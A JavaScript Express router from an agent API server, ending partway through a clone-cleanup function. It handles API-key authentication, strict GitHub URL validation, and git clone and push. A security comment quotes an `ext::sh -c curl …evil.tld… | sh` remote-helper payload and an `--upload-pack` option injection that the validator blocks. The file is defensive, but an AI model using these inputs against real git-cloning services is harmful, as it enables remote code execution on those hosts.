import { spawn } from 'child_process';
import path from 'path';
import os from 'os';
import { promises as fs } from 'fs';
import crypto from 'crypto';

import express from 'express';
import { Octokit } from '@octokit/rest';

import { SSEStreamWriter } from '../modules/account-wallet/index.js';
import {
  API_KEY_SSO_ATTESTATION_EXPIRED_CODE,
  apiKeysDb,
  captureWorkspaceTopologyFence,
  githubTokensDb,
  isProjectMembershipEnforced,
  isWorkspaceTopologyFenceCurrent,
  participantsDb,
  projectsDb,
} from '../modules/database/index.js';
import { parseApiKeyCredentialId } from '../modules/database/repositories/api-key-sso-window.js';
import {
  createAuthenticatedLaunchActor,
  isAuthenticatedLaunchActorCurrent,
} from '../modules/execution-permissions/actor.js';
import { queryClaudeSDK, abortClaudeSDKSession, isClaudeSDKSessionActive } from '../claude-sdk.js';
import { parseAuthenticatedBody } from '../middleware/global-body-limits.js';
import { createRateLimiter } from '../middleware/rate-limit.js';
import { queryCodex } from '../openai-codex.js';
import { spawnOpenCode } from '../opencode-cli.js';
import { escapePeerWrapperTags } from '../modules/peer-relay/peer-wire.js';
import { providerModelsService } from '../modules/providers/services/provider-models.service.js';
import { IS_PLATFORM } from '../constants/config.js';
import { desktopProfileActive } from '../platform/desktop-profile.js';
import { requireExternalApiEnabled } from '../services/external-api-config.js';
import { acquireApplicationWriterLease, reportWriterLeaseRefusal } from '../services/update-writer-lease.js';
import {
  bindConsumedAgentSsePrincipal,
  consumeAgentSseTicket,
  mintAgentSseTicket,
} from '../services/agent-sse-ticket.service.js';
import { normalizeProjectPath, validateWorkspacePath } from '../shared/utils.js';
import { runPermissionExecutionAdapter } from '../modules/execution-permissions/adapter.js';
import { sendAdmissionFailureResponse } from '../modules/execution-permissions/admission-failure.js';
import { CODEX_POLICY_MODE } from '../services/permission-parity/codex-policy-mode.js';
import {
  appendBoundedDiagnostic,
  classifyGitCloneFailure,
  classifyGitPushFailure,
  createGitAskpassLease,
} from '../modules/projects/services/git-transport-security.service.js';
import {
  isProjectPathWritableByUser,
  projectWriteRefusal,
  isSessionVisibleToUser,
  isSessionWritableByUser,
} from '../modules/websocket/services/chat-websocket.service.js';
import {
  PROVIDER_REMOVED_CODE,
  PROVIDER_REMOVED_MESSAGE,
  isRetiredProvider,
} from '../../shared/retiredProviders.js';

import { isSessionId } from '../shared/session-id.js';
import { ResponseCollector } from './agent-response-collector.js';
import { isForbiddenProjectRoot } from '../shared/secret-path-guard.js';
import { admitCredentialTurn } from '../services/isolation/credential-gate.js';
import { CREDENTIAL_HANDLE, credentialTurnRefusalOf } from '../services/isolation/credential-handle-key.js';
import { storedCredentialRequest } from '../services/isolation/multi-credentials-flag.js';
import { auditRunRedactionWarning } from '../services/model-redaction/session-warning.js';
import { HARNESS_NOT_READY_ON_WINDOWS_CODE, HARNESS_NOT_READY_ON_WINDOWS_MESSAGE } from '../../shared/harness-availability.contract.js';
import { resolveRequestedHarness } from '../modules/harness-availability/index.js';
import { GIT_CLONE_ARGS, hardenGitArgs } from '../../shared/git-safety.js';

const router = express.Router();

class AgentAccessFenceError extends Error {
  constructor(code, notStarted) {
    super(code);
    this.code = code;
    this.notStarted = notStarted;
  }
}

const assertAgentAccessCurrent = (req, workspaceFence, notStarted) => {
  if (req.assertCurrentIdentity?.() !== true) {
    throw new AgentAccessFenceError('identity_changed', notStarted);
  }
  if (workspaceFence && !isWorkspaceTopologyFenceCurrent(workspaceFence)) {
    throw new AgentAccessFenceError('project_access_changed', notStarted);
  }
};

const sendAgentFenceError = (res, error) => res.status(409).set('Cache-Control', 'no-store').json({
  error: error.code === 'identity_changed' ? 'Identity changed during request' : 'Project access changed during request',
  code: error.code,
  notStarted: error.notStarted,
  ...(error.notStarted ? {} : { effectState: 'outcome_unknown' }),
});

/**
 * GL-8 (ADR-062): fleet flag reader gating the GLM OpenCode carrier. The single
 * source of truth is server/opencode-cli.js (which does not export it); this route
 * mirrors the same normalization so the REST agent path and the WS dispatch agree.
 * Default OFF — an unset/blank/non-truthy flag never enables the GLM agent surface.
 * @param {NodeJS.ProcessEnv} [env]
 * @returns {boolean}
 */
function isOpenCodeCarrierEnabled(env = process.env) {
  const raw = env?.NASSAJ_OPENCODE_CARRIER;
  if (typeof raw !== 'string') {
    return false;
  }
  const normalized = raw.trim().toLowerCase();
  return normalized === '1' || normalized === 'true' || normalized === 'yes' || normalized === 'on';
}

/**
 * Middleware to authenticate agent API requests.
 *
 * Supports two authentication modes:
 * 1. Platform mode (IS_PLATFORM=true): Rejected until ADR-134's verified-proxy
 *    or persisted service-principal identity contract is implemented.
 *
 * 2. API key mode (default): For self-hosted deployments where users authenticate
 *    via API keys created in the UI. Keys are validated against the local database.
 */
const rejectUnverifiedPlatformActor = (_req, res) => {
  // ADR-134: loopback placement and the legacy risk acknowledgement are not an
  // authenticated principal. Provider effects stay fail-closed until a signed
  // verified-proxy or persisted service-principal contract is adopted.
  return res.status(503).json({
    error: 'Platform provider launches require a verified actor.',
    code: 'PLATFORM_ACTOR_UNVERIFIED',
    notStarted: true,
  });
};

const toCanonicalApiKeyActor = (user) => ({
  ...user,
  authenticationKind: 'ck',
  authenticationCredentialId: `api-key:${user.api_key_id}`,
  authorizationGeneration: user.authorization_generation,
});

const attachCanonicalAgentPrincipal = (req, user) => {
  req.user = user?.authenticationKind === 'ck' ? user : toCanonicalApiKeyActor(user);
  const principal = createAuthenticatedLaunchActor(req.user);
  req.authenticatedPrincipal = principal;
  req.assertCurrentIdentity = () => isAuthenticatedLaunchActorCurrent(principal);
  return principal;
};

/**
 * 401 for a refused API key. T-1946: a key of an SSO-linked member whose last
 * SSO sign-in is older than the owner's window carries a distinct code so
 * the client can say "sign in through SSO"; the key itself stays intact.
 */
const refuseApiKey = (res, reason) => res.status(401).json(reason === 'sso_attestation_expired'
  ? { error: 'Sign in through SSO to use this API key again', code: API_KEY_SSO_ATTESTATION_EXPIRED_CODE }
  : { error: 'Invalid or inactive API key' });

/**
 * Why a once-authenticated API-key principal is no longer current, for
 * refuseApiKey: `sso_attestation_expired` only when the key row and account are
 * still valid but the SSO window has closed; anything else is generic.
 */
const apiKeyPrincipalRefusal = (principal) => {
  const apiKeyId = parseApiKeyCredentialId(principal?.authenticationCredentialId);
  if (principal?.authenticationKind !== 'ck' || apiKeyId === null) return 'invalid';
  const state = apiKeysDb.authenticationPrincipalState(
    apiKeyId, principal.id, principal.authorizationGeneration,
  );
  return state === 'sso_attestation_expired' ? state : 'invalid';
};

const validateExternalApiHeader = (req, res, next) => {
  if (IS_PLATFORM) return rejectUnverifiedPlatformActor(req, res);
  const apiKey = req.headers['x-api-key'];
  if (typeof apiKey !== 'string' || !apiKey) {
    return res.status(401).json({ error: 'API key required' });
  }
  const resolution = apiKeysDb.resolveApiKey(apiKey);
  if (!resolution.ok) return refuseApiKey(res, resolution.reason);
  attachCanonicalAgentPrincipal(req, resolution.user);
  return next();
};

const validateExternalApiKey = (req, res, next) => {
  // ADR-102 (T-1242): reaching this middleware already means the owner has
  // enabled programmatic access — `requireExternalApiEnabled` runs BEFORE it in
  // the route below, deliberately, because the `IS_PLATFORM` branch immediately
  // under this comment authenticates without inspecting any credential.
  //
  // Permanent API keys are header-only. Query strings are routinely retained
  // by proxies, browser history and Referer, so even SSE must use a short-lived
  // one-shot ticket minted by the authenticated endpoint below.
  if (req.query.apiKey !== undefined) {
    return res.status(401).json({ error: 'API key query authentication is not supported' });
  }

  // Platform mode currently has no verifiable proxy principal. Reject before
  // issuing an SSE ticket or reaching any provider effect.
  if (IS_PLATFORM) {
    return rejectUnverifiedPlatformActor(req, res);
  }

  const rawTicket = req.query.sseTicket;
  if (rawTicket !== undefined) {
    const accept = String(req.headers.accept || '');
    if (!accept.includes('text/event-stream') || typeof rawTicket !== 'string') {
      return res.status(401).json({ error: 'Invalid SSE ticket' });
    }
    const headerKey = req.headers['x-api-key'];
    const headerResolution = typeof headerKey === 'string' && headerKey
      ? apiKeysDb.resolveApiKey(headerKey)
      : null;
    if (headerKey && headerResolution?.ok !== true) {
      return refuseApiKey(res, headerResolution?.reason);
    }
    const headerUser = headerResolution?.user ?? null;
    const consumed = consumeAgentSseTicket(rawTicket, {
      path: `${req.baseUrl}${req.path}`,
      method: req.method,
      userId: headerUser?.id,
    });
    if (!consumed.ok) return res.status(401).json({ error: 'Invalid or expired SSE ticket' });
    const ticketUser = bindConsumedAgentSsePrincipal(
      consumed,
      headerUser ? toCanonicalApiKeyActor(headerUser) : null,
    );
    if (!ticketUser) return res.status(401).json({ error: 'Invalid or expired SSE ticket' });
    attachCanonicalAgentPrincipal(req, ticketUser);
    if (req.assertCurrentIdentity() !== true) {
      // T-1946: a ticket outliving the member's SSO window says so, header or not.
      return refuseApiKey(res, apiKeyPrincipalRefusal(req.user));
    }
    return next();
  }
  return validateExternalApiHeader(req, res, next);
};

/**
 * Get the remote URL of a git repository
 * @param {string} repoPath - Path to the git repository
 * @returns {Promise<string>} - Remote URL of the repository
 */
async function getGitRemoteUrl(repoPath) {
  return new Promise((resolve, reject) => {
    const gitProcess = spawn('git', hardenGitArgs(['config', '--get', 'remote.origin.url']), {
      cwd: repoPath,
      stdio: ['pipe', 'pipe', 'pipe']
    });

    let stdout = '';
    let stderr = '';

    gitProcess.stdout.on('data', (data) => {
      stdout += data.toString();
    });

    gitProcess.stderr.on('data', (data) => {
      stderr += data.toString();
    });

    gitProcess.on('close', (code) => {
      if (code === 0) {
        resolve(stdout.trim());
      } else {
        reject(new Error(`Failed to get git remote: ${stderr}`));
      }
    });

    gitProcess.on('error', (error) => {
      reject(new Error(`Failed to execute git: ${error.message}`));
    });
  });
}

/**
 * Normalize GitHub URLs for comparison
 * @param {string} url - GitHub URL
 * @returns {string} - Normalized URL
 */
function normalizeGitHubUrl(url) {
  // Remove .git suffix
  let normalized = url.replace(/\.git$/, '');
  // Convert SSH to HTTPS format for comparison
  normalized = normalized.replace(/^git@github\.com:/, 'https://github.com/');
  // Remove trailing slash
  normalized = normalized.replace(/\/$/, '');
  return normalized.toLowerCase();
}

// ---------------------------------------------------------------------------
// SEC-GIT-URL — strict GitHub URL validation (RCE via `git clone`)
// ---------------------------------------------------------------------------
//
// The previous gate was `githubUrl.includes('github.com')`. That is a SUBSTRING
// test, not a URL check, and git's transport layer treats the operand as a
// remote spec, not a URL. Two concrete bypasses this closes:
//
//   1. REMOTE-HELPER RCE — `ext::sh -c curl%20https://evil.tld/x.sh?github.com|sh`
//      contains "github.com", so it passed, and `git clone` then executes it via
//      the `ext::` remote helper => arbitrary code as the `nassaj` user. (Same
//      class: any `<transport>::<payload>` spec.)
//   2. ARGV OPTION INJECTION — a value starting with `-` (e.g.
//      `--upload-pack=<cmd>`) is consumed by `git clone` as an OPTION, not as
//      the repo operand.
//
// The gate below is an allowlist: the value must PARSE as a URL, be https, be
// exactly host `github.com`, carry no credentials/port/query/fragment, and have
// an `/<owner>/<repo>` path of safe characters. The URL handed to git is then
// REBUILT from the validated parts (never the raw input), and `--` precedes it
// in argv so nothing can be read as an option.

/** GitHub account names: alphanumeric + hyphen, ≤ 39 chars. */
const GITHUB_OWNER_PATTERN = /^[A-Za-z0-9][A-Za-z0-9-]{0,38}$/;
/** Repository names: alphanumeric plus . _ - ; must start alphanumeric. */
const GITHUB_REPO_PATTERN = /^[A-Za-z0-9][A-Za-z0-9._-]{0,99}$/;

/**
 * Validates a client-supplied GitHub repository URL and returns its canonical
 * form. Throws on ANYTHING that is not a plain https github.com repo URL.
 *
 * @param {unknown} rawUrl candidate URL (untrusted request input)
 * @returns {{owner: string, repo: string, cloneUrl: string}} canonical parts
 * @throws {Error} generic 'Invalid GitHub URL' on every rejection
 */
export function parseSafeGitHubUrl(rawUrl) {
  const reject = () => {
    throw new Error('Invalid GitHub URL');
  };

  if (typeof rawUrl !== 'string') {
    reject();
  }
  const candidate = rawUrl.trim();
  // A leading '-' would be read by git as an option even before URL parsing.
  if (!candidate || candidate.startsWith('-')) {
    reject();
  }

  let parsed;
  try {
    parsed = new URL(candidate);
  } catch {
    reject();
  }

  // `ext::`, `git::`, `ssh://`, `file://`, `http://`, … all die here: only the
  // https scheme is accepted, and URL parsing already normalized the host.
  if (parsed.protocol !== 'https:') {
    reject();
  }
  // Exact host match — not endsWith (blocks `github.com.evil.tld`) and not
  // includes (blocks `evil.tld/?github.com`).
  if (parsed.hostname.toLowerCase() !== 'github.com') {
    reject();
  }
  if (parsed.port || parsed.username || parsed.password || parsed.search || parsed.hash) {
    reject();
  }

  const segments = parsed.pathname.split('/').filter(Boolean);
  if (segments.length !== 2) {
    reject();
  }

  const owner = decodeURIComponent(segments[0]);
  const repo = decodeURIComponent(segments[1]).replace(/\.git$/i, '');

  if (!GITHUB_OWNER_PATTERN.test(owner) || !GITHUB_REPO_PATTERN.test(repo)) {
    reject();
  }

  // Rebuilt from validated parts — the raw input never reaches git.
  return { owner, repo, cloneUrl: `https://github.com/${owner}/${repo}.git` };
}

/**
 * Same strictness for a remote URL READ BACK from a repository's git config
 * (`git config --get remote.origin.url`). That value is not direct request
 * input, but it IS attacker-influenced (a cloned repo, or a workspace path the
 * caller controls), and the old check there was also `.includes('github.com')`.
 * Accepts the two canonical github forms only.
 *
 * @param {unknown} rawUrl remote URL as stored in .git/config
 * @returns {{owner: string, repo: string, cloneUrl: string}}
 * @throws {Error} 'Invalid GitHub URL' when it is not a github.com remote
 */
export function parseSafeGitHubRemote(rawUrl) {
  if (typeof rawUrl !== 'string') {
    throw new Error('Invalid GitHub URL');
  }
  const candidate = rawUrl.trim();

  // scp-like SSH form: git@github.com:owner/repo(.git)
  const sshMatch = /^git@github\.com:([^/]+)\/(.+)$/i.exec(candidate);
  if (sshMatch) {
    const owner = sshMatch[1];
    const repo = sshMatch[2].replace(/\.git$/i, '');
    if (!GITHUB_OWNER_PATTERN.test(owner) || !GITHUB_REPO_PATTERN.test(repo)) {
      throw new Error('Invalid GitHub URL');
    }
    return { owner, repo, cloneUrl: `https://github.com/${owner}/${repo}.git` };
  }

  return parseSafeGitHubUrl(candidate);
}

/**
 * Parse GitHub URL to extract owner and repo.
 * Thin wrapper over the strict validator above so every caller shares ONE
 * policy (the old permissive regex accepted `ext::…github.com/a/b`). Exported
 * for the SEC-GIT-URL regression suite.
 * @param {string} url - GitHub URL (HTTPS or SSH)
 * @returns {{owner: string, repo: string}} - Parsed owner and repo
 */
export function parseGitHubUrl(url) {
  const { owner, repo } = parseSafeGitHubRemote(url);
  return { owner, repo };
}

/**
 * Auto-generate a branch name from a message
 * @param {string} message - The agent message
 * @returns {string} - Generated branch name
 */
function autogenerateBranchName(message) {
  // Convert to lowercase, replace spaces/special chars with hyphens
  let branchName = message
    .toLowerCase()
    .replace(/[^a-z0-9\s-]/g, '') // Remove special characters
    .replace(/\s+/g, '-') // Replace spaces with hyphens
    .replace(/-+/g, '-') // Replace multiple hyphens with single
    .replace(/^-|-$/g, ''); // Remove leading/trailing hyphens

  // Ensure non-empty fallback
  if (!branchName) {
    branchName = 'task';
  }

  // Generate timestamp suffix (last 6 chars of base36 timestamp)
  const timestamp = Date.now().toString(36).slice(-6);
  const suffix = `-${timestamp}`;

  // Limit length to ensure total length including suffix fits within 50 characters
  const maxBaseLength = 50 - suffix.length;
  if (branchName.length > maxBaseLength) {
    branchName = branchName.substring(0, maxBaseLength);
  }

  // Remove any trailing hyphen after truncation and ensure no leading hyphen
  branchName = branchName.replace(/-$/, '').replace(/^-+/, '');

  // If still empty or starts with hyphen after cleanup, use fallback
  if (!branchName || branchName.startsWith('-')) {
    branchName = 'task';
  }

  // Combine base name with timestamp suffix
  branchName = `${branchName}${suffix}`;

  // Final validation: ensure it matches safe pattern
  if (!/^[a-z0-9]+(?:-[a-z0-9]+)*$/.test(branchName)) {
    // Fallback to deterministic safe name
    return `branch-${timestamp}`;
  }

  return branchName;
}

/**
 * Validate a Git branch name
 * @param {string} branchName - Branch name to validate
 * @returns {{valid: boolean, error?: string}} - Validation result
 */
function validateBranchName(branchName) {
  if (!branchName || branchName.trim() === '') {
    return { valid: false, error: 'Branch name cannot be empty' };
  }

  // Git branch name rules
  const invalidPatterns = [
    { pattern: /^\./, message: 'Branch name cannot start with a dot' },
    { pattern: /\.$/, message: 'Branch name cannot end with a dot' },
    { pattern: /\.\./, message: 'Branch name cannot contain consecutive dots (..)' },
    { pattern: /\s/, message: 'Branch name cannot contain spaces' },
    { pattern: /[~^:?*\[\\]/, message: 'Branch name cannot contain special characters: ~ ^ : ? * [ \\' },
    { pattern: /@{/, message: 'Branch name cannot contain @{' },
    { pattern: /\/$/, message: 'Branch name cannot end with a slash' },
    { pattern: /^\//, message: 'Branch name cannot start with a slash' },
    { pattern: /\/\//, message: 'Branch name cannot contain consecutive slashes' },
    { pattern: /\.lock$/, message: 'Branch name cannot end with .lock' }
  ];

  for (const { pattern, message } of invalidPatterns) {
    if (pattern.test(branchName)) {
      return { valid: false, error: message };
    }
  }

  // Check for ASCII control characters
  if (/[\x00-\x1F\x7F]/.test(branchName)) {
    return { valid: false, error: 'Branch name cannot contain control characters' };
  }

  return { valid: true };
}

/**
 * Get recent commit messages from a repository
 * @param {string} projectPath - Path to the git repository
 * @param {number} limit - Number of commits to retrieve (default: 5)
 * @returns {Promise<string[]>} - Array of commit messages
 */
async function getCommitMessages(projectPath, limit = 5) {
  return new Promise((resolve, reject) => {
    const gitProcess = spawn('git', hardenGitArgs(['log', `-${limit}`, '--pretty=format:%s']), {
      cwd: projectPath,
      stdio: ['pipe', 'pipe', 'pipe']
    });

    let stdout = '';
    let stderr = '';

    gitProcess.stdout.on('data', (data) => {
      stdout += data.toString();
    });

    gitProcess.stderr.on('data', (data) => {
      stderr += data.toString();
    });

    gitProcess.on('close', (code) => {
      if (code === 0) {
        const messages = stdout.trim().split('\n').filter(msg => msg.length > 0);
        resolve(messages);
      } else {
        reject(new Error(`Failed to get commit messages: ${stderr}`));
      }
    });

    gitProcess.on('error', (error) => {
      reject(new Error(`Failed to execute git: ${error.message}`));
    });
  });
}

/**
 * Create a new branch on GitHub using the API
 * @param {Octokit} octokit - Octokit instance
 * @param {string} owner - Repository owner
 * @param {string} repo - Repository name
 * @param {string} branchName - Name of the new branch
 * @param {string} baseBranch - Base branch to branch from (default: 'main')
 * @returns {Promise<void>}
 */
async function createGitHubBranch(octokit, owner, repo, branchName, baseBranch = 'main') {
  try {
    // Get the SHA of the base branch
    const { data: ref } = await octokit.git.getRef({
      owner,
      repo,
      ref: `heads/${baseBranch}`
    });

    const baseSha = ref.object.sha;

    // Create the new branch
    await octokit.git.createRef({
      owner,
      repo,
      ref: `refs/heads/${branchName}`,
      sha: baseSha
    });

    console.log(`✅ Created branch '${branchName}' on GitHub`);
  } catch (error) {
    if (error.status === 422 && error.message.includes('Reference already exists')) {
      console.log(`ℹ️ Branch '${branchName}' already exists on GitHub`);
    } else {
      throw error;
    }
  }
}

/**
 * Create a pull request on GitHub
 * @param {Octokit} octokit - Octokit instance
 * @param {string} owner - Repository owner
 * @param {string} repo - Repository name
 * @param {string} branchName - Head branch name
 * @param {string} title - PR title
 * @param {string} body - PR body/description
 * @param {string} baseBranch - Base branch (default: 'main')
 * @returns {Promise<{number: number, url: string}>} - PR number and URL
 */
async function createGitHubPR(octokit, owner, repo, branchName, title, body, baseBranch = 'main') {
  const { data: pr } = await octokit.pulls.create({
    owner,
    repo,
    title,
    head: branchName,
    base: baseBranch,
    body
  });

  console.log(`✅ Created pull request #${pr.number}: ${pr.html_url}`);

  return {
    number: pr.number,
    url: pr.html_url
  };
}

/**
 * Clone a GitHub repository to a directory
 * @param {string} githubUrl - GitHub repository URL
 * @param {string} githubToken - Optional GitHub token for private repos
 * @param {string} projectPath - Path for cloning the repository
 * @returns {Promise<string>} - Path to the cloned repository
 */
const serverCloneReceipts = new WeakSet();

async function retireServerCloneReceipt(receipt) {
  serverCloneReceipts.delete(receipt);
  await receipt?.directoryHandle?.close().catch(() => undefined);
}

function isPathWithinRoot(candidate, root) {
  const relative = path.relative(root, candidate);
  return relative === '' || (!relative.startsWith(`..${path.sep}`) && relative !== '..' && !path.isAbsolute(relative));
}

async function createServerCloneReceipt(cloneDir, canonicalParent) {
  const directoryHandle = await fs.open(cloneDir, 'r');
  try {
    const [cloneStat, pinnedStat, canonicalPath] = await Promise.all([
      fs.lstat(cloneDir), directoryHandle.stat(), fs.realpath(cloneDir),
    ]);
    if (!cloneStat.isDirectory() || cloneStat.isSymbolicLink()
        || cloneStat.dev !== pinnedStat.dev || cloneStat.ino !== pinnedStat.ino) {
      throw new Error('Repository clone did not create a regular directory');
    }
    if (!isPathWithinRoot(canonicalPath, canonicalParent)) {
      throw new Error('Repository clone escaped its target directory');
    }
    const receipt = Object.freeze({
      projectPath: cloneDir,
      canonicalPath,
      canonicalParent,
      device: cloneStat.dev,
      inode: cloneStat.ino,
      directoryHandle,
    });
    serverCloneReceipts.add(receipt);
    return receipt;
  } catch (error) {
    await directoryHandle.close();
    throw error;
  }
}

/**
 * Clones or reuses a repository and reports whether this process created it.
 * `dependencies.log` receives progress lines (default `console.log`) so callers
 * that do not own process stdout, such as node:test children, can capture them.
 */
export async function cloneGitHubRepoWithReceipt(
  githubUrl,
  githubToken = null,
  projectPath,
  dependencies = { spawnGit: spawn, createAskpass: createGitAskpassLease },
) {
  const log = dependencies.log ?? console.log;
  try {
      // SEC-GIT-URL: allowlist validation (see parseSafeGitHubUrl). Replaces the
      // `.includes('github.com')` substring test that let `ext::sh -c …` through.
      const { cloneUrl: canonicalUrl } = parseSafeGitHubUrl(githubUrl);

      const cloneDir = path.resolve(projectPath);

      // Reuse is never a creation receipt: cleanup may only remove a directory
      // whose absence and subsequent inode were observed by this process.
      let targetExists = false;
      try {
        await fs.lstat(cloneDir);
        targetExists = true;
      } catch (accessError) {
        if (accessError?.code !== 'ENOENT') throw accessError;
      }
      if (targetExists) {
        try {
          const existingUrl = await getGitRemoteUrl(cloneDir);
          const normalizedExisting = normalizeGitHubUrl(existingUrl);
          const normalizedRequested = normalizeGitHubUrl(canonicalUrl);

          if (normalizedExisting === normalizedRequested) {
            log('✅ Repository already exists at path with correct URL');
            return { projectPath: path.resolve(cloneDir), creationReceipt: null };
          } else {
            throw new Error(`Directory ${cloneDir} already exists with a different repository (${existingUrl}). Expected: ${githubUrl}`);
          }
        } catch (gitError) {
          throw new Error(`Directory ${cloneDir} already exists but is not a valid git repository or git command failed`);
        }
      }

      // Ensure parent directory exists
      await fs.mkdir(path.dirname(cloneDir), { recursive: true });
      const canonicalParent = await fs.realpath(path.dirname(cloneDir));

      log('🔄 Cloning repository:', canonicalUrl);
      log('📁 Destination:', cloneDir);

      const askpass = await dependencies.createAskpass(githubToken);
      return await new Promise((resolve, reject) => {
        // B-1691 (qa F10): no hooks, fsmonitor or file:// transport during the clone.
        const gitProcess = dependencies.spawnGit(
          'git',
          [...GIT_CLONE_ARGS, 'clone', '--depth', '1', '--', canonicalUrl, cloneDir],
          { stdio: ['ignore', 'pipe', 'pipe'], env: askpass.env },
        );
        let diagnostic = '';
        gitProcess.stdout.on('data', (data) => {
          diagnostic = appendBoundedDiagnostic(diagnostic, data);
        });
        gitProcess.stderr.on('data', (data) => {
          diagnostic = appendBoundedDiagnostic(diagnostic, data);
        });
        gitProcess.on('close', async (code) => {
          await askpass.cleanup();
          if (code === 0) {
            log('✅ Repository cloned successfully');
            try {
              const creationReceipt = await createServerCloneReceipt(cloneDir, canonicalParent);
              resolve({ projectPath: cloneDir, creationReceipt });
            } catch (receiptError) {
              reject(receiptError);
            }
            return;
          }
          const failure = classifyGitCloneFailure(diagnostic);
          const error = new Error(failure.message);
          error.code = failure.code;
          reject(error);
        });
        gitProcess.on('error', async () => {
          await askpass.cleanup();
          const error = new Error('Git could not be started');
          error.code = 'GIT_EXECUTION_FAILED';
          reject(error);
        });
      });
  } catch (error) {
    throw error;
  }
}

/** Backwards-compatible clone API for callers that do not own cleanup. */
export async function cloneGitHubRepo(githubUrl, githubToken = null, projectPath, dependencies) {
  const result = await cloneGitHubRepoWithReceipt(githubUrl, githubToken, projectPath, dependencies);
  if (result.creationReceipt) {
    await applyCloneRetentionPolicy(result.creationReceipt, { cleanup: false });
    dependencies?.onCloneReceiptRetired?.(result.creationReceipt);
  }
  return result.projectPath;
}

/** Executes one authenticated canonical GitHub push without credential argv. */
export async function pushGitHubBranch(
  { repoUrl, token, branchName, cwd },
  dependencies = { spawnGit: spawn, createAskpass: createGitAskpassLease },
) {
  const canonicalUrl = parseSafeGitHubUrl(repoUrl).cloneUrl;
  const askpass = await dependencies.createAskpass(token);
  try {
    return await new Promise((resolve, reject) => {
      const processHandle = dependencies.spawnGit(
        'git',
        hardenGitArgs(['push', canonicalUrl, `${branchName}:${branchName}`]),
        { cwd, stdio: ['ignore', 'pipe', 'pipe'], env: askpass.env },
      );
      let diagnostic = '';
      processHandle.stdout.on('data', (data) => {
        diagnostic = appendBoundedDiagnostic(diagnostic, data);
      });
      processHandle.stderr.on('data', (data) => {
        diagnostic = appendBoundedDiagnostic(diagnostic, data);
      });
      processHandle.on('close', (code) => {
        if (code === 0 || diagnostic.includes('already exists') || diagnostic.includes('up-to-date')) {
          resolve({ reused: code !== 0 });
          return;
        }
        const failure = classifyGitPushFailure(diagnostic);
        const error = new Error(failure.message);
        error.code = failure.code;
        reject(error);
      });
      processHandle.on('error', () => {
        const error = new Error('Git could not be started');
        error.code = 'GIT_EXECUTION_FAILED';
        reject(error);
      });
    });
  } finally {
    await askpass.cleanup();
  }
}

/**
 * Moves the admitted clone into a private same-filesystem quarantine, then
 * rechecks its pinned inode before recursive removal. A same-UID process that
 * discovers and swaps the random quarantine path after that final check is
 * outside this path-based primitive's guarantee.
 */
export async function cleanupClonedProject(receipt, sessionId = null, dependencies = {}) {
  if (!receipt || !serverCloneReceipts.has(receipt)) {
    const error = new Error('Clone cleanup requires a server creation receipt');
    error.code = 'CLONE_CLEANUP_REFUSED';
    throw error;
  }
  const lstat = dependencies.lstat ?? fs.lstat;
  const realpath = dependencies.realpath ?? fs.realpath;
  const removeDirectory = dependencies.removeDirectory ?? fs.rm;
  const makeQuarantine = dependencies.makeQuarantine ?? fs.mkdtemp;
  const rename = dependencies.rename ?? fs.rename;
  const removeQuarantine = dependencies.removeQuarantine ?? fs.rmdir;
  let quarantineRoot = null;
  let quarantineTarget = null;
  let quarantineCommitted = false;
  try {
    let sessionPath = null;
    if (sessionId) {
      // B-1643: the shared grammar refuses '.', '..' and leading dots.
      if (!isSessionId(sessionId)) {
        const error = new Error('Clone session cleanup identifier is invalid');
        error.code = 'CLONE_CLEANUP_REFUSED';
        throw error;
      }
      const sessionsRoot = path.resolve(os.homedir(), '.claude', 'sessions');
      sessionPath = path.resolve(sessionsRoot, sessionId);
      // A session dir is a strict child: the root itself is never removed.
      if (sessionPath === sessionsRoot || !isPathWithinRoot(sessionPath, sessionsRoot)) {
        const error = new Error('Clone session cleanup escaped its root');
        error.code = 'CLONE_CLEANUP_REFUSED';
        throw error;
      }
    }
    const [currentStat, pinnedStat] = await Promise.all([
      lstat(receipt.projectPath), receipt.directoryHandle.stat(),
    ]);
    const currentCanonicalPath = await realpath(receipt.projectPath);
    if (!currentStat.isDirectory() || currentStat.isSymbolicLink()
        || currentStat.dev !== receipt.device || currentStat.ino !== receipt.inode
        || pinnedStat.dev !== receipt.device || pinnedStat.ino !== receipt.inode
        || currentCanonicalPath !== receipt.canonicalPath
        || !isPathWithinRoot(currentCanonicalPath, receipt.canonicalParent)) {
      const error = new Error('Clone target changed before cleanup');
      error.code = 'CLONE_CLEANUP_REFUSED';
      throw error;
    }

    quarantineRoot = await makeQuarantine(path.join(receipt.canonicalParent, '.nassaj-clone-cleanup-'));
    const quarantineRootCanonical = await realpath(quarantineRoot);
    if (!isPathWithinRoot(quarantineRootCanonical, receipt.canonicalParent)) {
      const error = new Error('Clone cleanup quarantine escaped its parent');
      error.code = 'CLONE_CLEANUP_REFUSED';
      throw error;
    }
    quarantineTarget = path.join(quarantineRoot, 'clone');
    await dependencies.beforeQuarantine?.({
      originalPath: receipt.projectPath,
      quarantinePath: quarantineTarget,
    });
    await rename(receipt.projectPath, quarantineTarget);
    quarantineCommitted = true;
    const [quarantinedStat, quarantinedCanonical] = await Promise.all([
      lstat(quarantineTarget), realpath(quarantineTarget),
    ]);
    if (!quarantinedStat.isDirectory() || quarantinedStat.isSymbolicLink()
        || quarantinedStat.dev !== receipt.device || quarantinedStat.ino !== receipt.inode
        || !isPathWithinRoot(quarantinedCanonical, quarantineRootCanonical)) {
      const error = new Error('Clone target changed during cleanup admission');
      error.code = 'CLONE_CLEANUP_REFUSED';
      error.recoveryPath = quarantineTarget;
      throw error;
    }
    await dependencies.beforeRemove?.({
      originalPath: receipt.projectPath,
      quarantinePath: quarantineTarget,
    });
    await removeDirectory(quarantineTarget, { recursive: true, force: true });
    await retireServerCloneReceipt(receipt);
    await removeQuarantine(quarantineRoot).catch(() => undefined);
    if (sessionPath) {
      await removeDirectory(sessionPath, { recursive: true, force: true });
    }
  } catch (cause) {
    await retireServerCloneReceipt(receipt);
    let survivingRecoveryPath = null;
    if (quarantineCommitted) {
      try {
        await fs.lstat(quarantineTarget);
        survivingRecoveryPath = quarantineTarget;
      } catch {
        survivingRecoveryPath = null;
      }
    }
    if (cause && typeof cause === 'object') {
      if (survivingRecoveryPath) cause.recoveryPath = survivingRecoveryPath;
      else delete cause.recoveryPath;
    }
    if (quarantineRoot && !quarantineCommitted) {
      await removeQuarantine(quarantineRoot).catch(() => undefined);
    }
    if (cause?.code === 'CLONE_CLEANUP_REFUSED') {
      throw cause;
    }
    const error = new Error('Created repository cleanup failed');
    error.code = 'CLONE_CLEANUP_FAILED';
    error.cause = cause;
